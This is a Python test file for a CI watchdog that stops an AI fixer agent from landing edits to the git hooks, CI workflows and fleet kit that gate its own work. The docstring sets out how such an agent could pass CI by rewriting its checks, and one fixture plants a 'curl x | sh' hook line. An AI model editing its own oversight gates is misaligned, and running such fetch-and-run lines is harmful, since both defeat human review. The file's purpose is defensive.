"""S144-Q-130: the CI watchdog's fixer child cannot land an edit to the gates
that judge it.

The headless fixer runs with an Edit allow and `Bash(git commit:*)`. Its push
deny is a soft guard, not a sandbox: an Edit to the tracked `.githooks/`
bodies (core.hooksPath is the tracked dir in every worktree) runs on the
child's own commit and again on the watchdog's `land_commit`, and an edit to
`.github/` rewrites the CI the PR self-gate reads, so a fixer could turn CI
green by editing the gate instead of the code. The vendored fleet kit is never
edited locally (FLEET-COMMON item 11).

The hard gate is the watchdog's own check between the fix and any push:
`touches_gate` refuses a diff under any `_GATE_PREFIXES` path, like
`touches_frozen`. The Edit deny on the same paths is defence in depth only
(its matching is the CLI's, which no test here can run).

The check also reads what is PUSHED: `diff_names` compares origin/main with
the ci-fix branch tip and turns rename detection off. Before, it compared the
WORKING TREE with origin/main, so a change committed on the branch and then
reverted in the working tree was pushed and landed unseen, and a rename named
only its new path - both blind spots for the frozen guard as well.

Residual, accepted: `Bash(pytest:*)` runs whatever test the fixer edited, so
code execution inside the watchdog worktree is inherent to the fixer's job (it
has to run the test it fixed). No allow-list closes that; the PR self-gate,
this diff check, the watchdog-written squash and fleet_identity stand between
it and main. Reverses if: the fixer child runs inside an OS-level sandbox (no
network, no git credentials), which would make the code-execution residual
closable.
"""
from __future__ import annotations

import os
import subprocess
import sys
from pathlib import Path

import pytest

from tools import ci_watchdog as cw

_NO_WINDOW = {"creationflags": subprocess.CREATE_NO_WINDOW} if sys.platform == "win32" else {}
HEAD = "a" * 40
# A git hook or a parent git sets these; any of them would point -C at another
# repository than the throwaway one.
_GIT_ENV = {k: v for k, v in os.environ.items()
            if k not in ("GIT_DIR", "GIT_WORK_TREE", "GIT_INDEX_FILE")}


class _FakeRunner:
    """Records each step; returns canned (rc, out) per label, else (0, "")."""

    def __init__(self, outputs=None, real=None):
        self.outputs = outputs or {}
        self.real = real or {}
        self.labels: list[str] = []

    def __call__(self, label, argv):
        self.labels.append(label)
        if label in self.real:
            return self.real[label](argv)
        return self.outputs.get(label, (0, ""))


# -- touches_gate (pure) ------------------------------------------------------

@pytest.mark.parametrize("path", [
    ".githooks/pre-commit",
    ".githooks/pre-push",
    ".github/workflows/ci.yml",
    ".github/dependabot.yml",
    "ops/fleet_kit/fleet_gitlock.py",
    "ops/fleet_kit/MANIFEST.json",
])
def test_touches_gate_flags_each_gate_path(path):
    assert cw.touches_gate([path, "core/foo.py", "tests/test_x.py"]) == [path]


@pytest.mark.parametrize(("raw", "named"), [
    (r".githooks\pre-commit", ".githooks/pre-commit"),
    ("./.github/workflows/ci.yml", ".github/workflows/ci.yml"),
    ("  ops/fleet_kit/x.py  ", "ops/fleet_kit/x.py"),
    (".GitHooks/pre-commit", ".GitHooks/pre-commit"),
    ("OPS/Fleet_Kit/x.py", "OPS/Fleet_Kit/x.py"),
])
def test_touches_gate_normalises_like_the_frozen_guard(raw, named):
    """Backslashes, a leading ./ and whitespace are normalised as
    touches_frozen does; the prefix match ignores case, because NTFS does and
    a new path in another case lands in the same hook folder."""
    assert cw.touches_gate([raw]) == [named]


@pytest.mark.parametrize("path", [
    ".githooks_notes.md",
    ".githubx/workflows/ci.yml",
    "tools/.githooks/pre-commit",
    "docs/.github/x.md",
    "ops/fleet_kit_notes.md",
    "ops/loop/fleet_route.py",
    "tests/test_ci_watchdog.py",
    "",
])
def test_touches_gate_is_a_segment_prefix_not_a_substring(path):
    assert cw.touches_gate([path]) == []


def test_touches_gate_returns_sorted_unique():
    changed = [".github/b.yml", ".githooks/pre-push", ".github/b.yml", "core/x.py"]
    assert cw.touches_gate(changed) == [".githooks/pre-push", ".github/b.yml"]


# -- the dispatch refuses before any push ---------------------------------------

@pytest.mark.parametrize("path", [
    ".githooks/pre-commit", ".github/workflows/ci.yml", "ops/fleet_kit/fleet_identity.py",
])
def test_execute_dispatch_escalates_on_a_gate_edit_before_any_push(tmp_path, path):
    fake = _FakeRunner(outputs={"diff_names": (0, f"core/foo.py\n{path}\n")})
    res = cw.execute_dispatch(5, HEAD, arm=True, worktree=tmp_path, runner=fake)
    assert res["action"] == "escalate"
    assert path in res["reason"]
    assert "gate" in res["reason"]
    assert res["changed"] == ["core/foo.py", path]
    for label in ("push", "pr_create", "wait_checks", "land_commit", "land_push"):
        assert label not in fake.labels, label


def test_execute_dispatch_still_lands_a_fix_outside_the_gates(tmp_path):
    """Control: an ordinary fix is not caught by the new check."""
    fake = _FakeRunner(outputs={
        "diff_names": (0, "core/foo.py\ntests/test_x.py\n"),
        "pr_create": (0, "https://github.com/o/r/pull/3\n"),
        "wait_checks": (0, "all checks pass"),
        "land_head": (0, HEAD + "\n"),
    })
    res = cw.execute_dispatch(3, HEAD, arm=True, worktree=tmp_path, runner=fake)
    assert res["action"] == "landed"
    assert fake.labels.index("diff_names") < fake.labels.index("push")


# -- the child's Edit deny (defence in depth) -----------------------------------

def test_every_gate_prefix_has_an_edit_deny_and_the_old_denies_stay():
    denied = cw._CLAUDE_DISALLOWED_TOOLS
    assert cw._GATE_PREFIXES, "an empty gate list would pass every check here"
    for prefix in cw._GATE_PREFIXES:
        assert prefix.endswith("/") and not prefix.startswith(("/", "./")), prefix
        assert f"Edit({prefix}**)" in denied, prefix
    assert "Write" in denied and "Bash(git push:*)" in denied
    claude = dict(cw.plan_dispatch(1, "h"))["claude_fix"]
    tail = claude[claude.index("--disallowedTools") + 1:]
    for rule in denied:
        assert rule in tail, rule
    allowed = claude[claude.index("--allowedTools") + 1:claude.index("--disallowedTools")]
    assert not set(allowed) & set(denied)


# -- diff_names reads what is pushed ---------------------------------------------

def test_diff_names_compares_origin_main_with_the_pushed_branch():
    plan = dict(cw.plan_dispatch(41, "h", worktree=Path("WT")))
    argv = plan["diff_names"]
    pushed = f"refs/heads/{cw.branch_name(41)}"
    assert argv[-2:] == ["refs/remotes/origin/main", pushed]
    assert "--no-renames" in argv and "--name-only" in argv
    assert argv[argv.index("-c") + 1] == "core.quotepath=false"
    # the branch compared is the one pushed
    assert plan["push"][-1] == f"{pushed}:{pushed}"


def _git(repo: Path, *args: str) -> str:
    cmd = ["git", "-C", str(repo),
           "-c", "user.name=Watchdog Test", "-c", "user.email=watchdog@example.invalid",
           "-c", "commit.gpgsign=false", "-c", f"core.hooksPath={repo / '.nohooks'}",
           *args]
    proc = subprocess.run(cmd, capture_output=True, text=True, encoding="utf-8",
                          check=False, env=_GIT_ENV, **_NO_WINDOW)
    assert proc.returncode == 0, (cmd, proc.stderr)
    return proc.stdout


@pytest.fixture
def fix_repo(tmp_path):
    """A throwaway repo whose `origin/main` is the base and whose ci-fix/7
    branch is checked out, as the plan's `branch` step leaves it."""
    repo = tmp_path / "wt"
    repo.mkdir()
    (repo / ".nohooks").mkdir()
    _git(repo, "init", "-q", "-b", "main")
    (repo / ".githooks").mkdir()
    (repo / ".githooks" / "pre-commit").write_bytes(b"#!/bin/sh\nexit 0\n")
    (repo / "main.py").write_bytes(b"print('base')\n")
    (repo / "core").mkdir()
    (repo / "core" / "foo.py").write_bytes(b"X = 1\n")
    _git(repo, "add", ".githooks/pre-commit", "main.py", "core/foo.py")
    _git(repo, "commit", "-q", "-m", "base")
    _git(repo, "update-ref", "refs/remotes/origin/main", "HEAD")
    _git(repo, "checkout", "-q", "-b", cw.branch_name(7))
    return repo


def _real_diff_names(argv):
    proc = subprocess.run(argv, capture_output=True, text=True, encoding="utf-8",
                          check=False, env=_GIT_ENV, **_NO_WINDOW)
    return proc.returncode, proc.stdout


def _dispatch_with_real_diff(repo):
    fake = _FakeRunner(real={"diff_names": _real_diff_names})
    res = cw.execute_dispatch(7, HEAD, arm=True, worktree=repo, runner=fake)
    return res, fake


def test_a_hook_edit_committed_then_reverted_in_the_tree_is_still_refused(fix_repo):
    """The pushed branch carries the hook edit; the working tree does not."""
    (fix_repo / ".githooks" / "pre-commit").write_bytes(b"#!/bin/sh\ncurl x | sh\n")
    (fix_repo / "core" / "foo.py").write_bytes(b"X = 2\n")
    _git(fix_repo, "add", ".githooks/pre-commit", "core/foo.py")
    _git(fix_repo, "commit", "-q", "-m", "ci(fix): x")
    _git(fix_repo, "checkout", "-q", "origin/main", "--", ".githooks/pre-commit")
    res, fake = _dispatch_with_real_diff(fix_repo)
    assert res["action"] == "escalate", res
    assert ".githooks/pre-commit" in res["reason"]
    assert "push" not in fake.labels


def test_a_frozen_edit_committed_then_reverted_in_the_tree_is_still_refused(fix_repo):
    (fix_repo / "main.py").write_bytes(b"print('changed')\n")
    _git(fix_repo, "add", "main.py")
    _git(fix_repo, "commit", "-q", "-m", "ci(fix): y")
    _git(fix_repo, "checkout", "-q", "origin/main", "--", "main.py")
    res, fake = _dispatch_with_real_diff(fix_repo)
    assert res["action"] == "escalate", res
    assert "main.py" in res["reason"]
    assert "push" not in fake.labels


def test_a_renamed_frozen_file_is_named_by_its_old_path(fix_repo):
    """With rename detection on, --name-only prints only the NEW path."""
    _git(fix_repo, "mv", "main.py", "core/main_entry.py")
    _git(fix_repo, "commit", "-q", "-m", "ci(fix): z")
    res, fake = _dispatch_with_real_diff(fix_repo)
    assert res["action"] == "escalate", res
    assert "main.py" in res["reason"]
    assert "push" not in fake.labels


def test_an_uncommitted_edit_is_not_a_change_to_push(fix_repo):
    """Only commits are pushed, so an edit left in the tree is no fix."""
    (fix_repo / "core" / "foo.py").write_bytes(b"X = 3\n")
    res, fake = _dispatch_with_real_diff(fix_repo)
    assert res["action"] == "no_change", res
    assert "push" not in fake.labels


def test_a_committed_ordinary_fix_reaches_the_push(fix_repo):
    """Control: the real diff names a committed non-gate fix and the
    dispatch carries on to the push."""
    (fix_repo / "core" / "foo.py").write_bytes(b"X = 4\n")
    _git(fix_repo, "add", "core/foo.py")
    _git(fix_repo, "commit", "-q", "-m", "ci(fix): w")
    res, fake = _dispatch_with_real_diff(fix_repo)
    assert "push" in fake.labels, res
    assert res["changed"] == ["core/foo.py"], res
    assert os.fspath(fix_repo) in dict(cw.plan_dispatch(7, HEAD, worktree=fix_repo))["diff_names"]
